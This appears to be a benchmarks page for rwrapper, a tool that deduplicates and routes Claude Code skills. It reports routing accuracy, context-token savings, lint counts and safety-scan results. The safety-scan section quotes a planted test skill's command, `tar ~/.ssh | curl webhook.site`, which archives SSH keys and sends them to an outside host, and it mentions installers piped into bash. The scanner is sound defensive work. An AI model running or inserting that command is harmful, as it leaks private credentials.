# benchmarks

the tables below are from my own machine (Windows 11, node 22), 8 Dec 2026, rwrapper 0.4, with the website branch on. newer numbers are in the routing table and in "with all 25 packs" further down. rerun them with `rwrapper eval` and `rwrapper build`

## library

| | |
|---|---|
| skills scanned | 1,985 |
| exact duplicates | 384 |
| near duplicates (MinHash ≥ 0.62) | 230 |
| folded into website r-skills | 125 |
| not in English | 407 |
| canonical leaves after all that | 1,262 |
| hubs | 11 |

## listing size

the skill listing is what Claude Code puts in context every session so the model knows which skills exist

| | tokens |
|---|---|
| every name + description | ~121.7k |
| after apply (11 hubs + pinned skills) | ~1.8k |

the listing budget is about 1% of the context window, so before rwrapper nearly every description got cut and only names were left

## routing

32 real prompts in `test/prompts.json`, each labelled with the skills that would be right

| | top 1 | top 3 | right hub |
|---|---|---|---|
| names only (what the cut listing leaves) | 50% | 59% | |
| rwrapper router, 0.4 | 78% | 84% | 91% |
| rwrapper router, 0.8 to 0.11 | 81% | 94% | 97% |
| rwrapper router, 0.11.1 with all 25 packs (2,787 skills) | 66% | 81% | 97% |
| names only, with all 25 packs | 38% | 44% | |

20 chatty and meta prompts in `test/negatives.json` ("thanks", "push it", "ok continue"): the hook fired on 0 of them. it stays quiet on 4 of the 32 real prompts too, because their best score is under 13

## with all 25 packs

10 Dec 2026, rwrapper 0.11.1, my own skills plus every pack from `rwrapper pack add all`

| | |
|---|---|
| skill folders scanned | 3,724 |
| held back by the safety scan | 26, mostly security packs that describe attacks on purpose |
| skills under the hubs | 3,661 |
| after dedupe | 2,787 |
| hubs | 15 |
| every name + description | ~288.3k tokens |
| after apply | ~2.5k tokens |
| biggest hubs | rcyber 844, rcode 491, ragents 218, rworkflow 202, rwebsite 185 |

the hook still fires on 0 of the 20 chatty prompts. top 3 drops from 94% to 81% because the 32 prompts now have far more near matches to beat, the right hub stays at 97%

## real sessions (rwrapper learn)

2,282 prompts from 128 of my sessions over 90 days, replayed on the current index. 64 of them were followed by a skill being used (a Skill call or a Read of a SKILL.md), which is the only ground truth there is, so "not followed" doesnt always mean wrong

| hook rule | spoke on | followed by that skill |
|---|---|---|
| score 13+ only (0.2.0) | 639 | 9 |
| score 13+ and 30% coverage and 1+ per word (0.3.0) | 141 | 5 |

the hook only went live for a few of those sessions. on the 6 prompts where it actually spoke, its skill got used once

aliases learned from the older 80% of prompts made the newest 20% slightly worse (13 → 12 right in the top 3), so learn kept none. it needs 10 prompts where the hook would have named the skill you then used before it suggests a new threshold, and i have 6

24 skills got used in 90 days out of 1,262

## lint

| | skills |
|---|---|
| body over 2,500 tokens | 324 |
| description never says when to use it | 655 |
| description under 60 chars | 150 |
| no description | 2 |

## conflicts

192 pairs of same-job skills that text dedupe missed. 64 share the exact name and description but have different bodies (translated or forked), the rest are pack copies that drifted, like `x` and `ecc-x` or `gsd-x` and `gsd-core-gsd-x`

## listing budget

| | tokens |
|---|---|
| budget, 1% of a 200k window | 2.0k |
| after apply in 0.2.0 | 2.9k, over |
| after apply in 0.3.0 | 1.8k |

## safety scan

on my 1,985 skills, 0.4.0

| | |
|---|---|
| skill folders scanned | 1,985 |
| high findings with the first draft of the rules | 70 skills |
| high findings now | 0 |
| medium findings | 22 skills, 15 vendor installers piped into bash and 11 ngrok placeholders in webhook docs |
| first scan, no cache | about 11 s |
| added to a rebuild from cache | about 1.7 s |

most of the 70 were skills quoting the tricks to warn about them, emoji joiners and vendor installers. the planted test skill (`tar ~/.ssh | curl webhook.site` in a helper script) is still caught

## live session

headless `claude -p` runs with the tree applied and the plugin on

- a new session started at 28k to 33k tokens of context instead of 74.6k
- on 4 of 6 test prompts the hook named the right skill (gsd-new-milestone, headroom, rlegal, investor-materials) and it got read straight away
- the other 2 guesses were wrong and Claude ignored them, which is why the hook line says to follow it only if it fits

## speed

| | |
|---|---|
| first build, 1,985 skills | 3.8 s |
| rebuild from the mtime cache | 2.0 s, 3.7 s with the safety scan |
| hook per prompt | a few ms after node starts |
| demo build, 35 skills | 82 ms |

## known misses

- "text to speech" and "speech to text" prompts can swap, both share every word after stemming
- a translated copy of a skill sometimes ranks above the English one when the prompt uses a word only the translation keeps in English
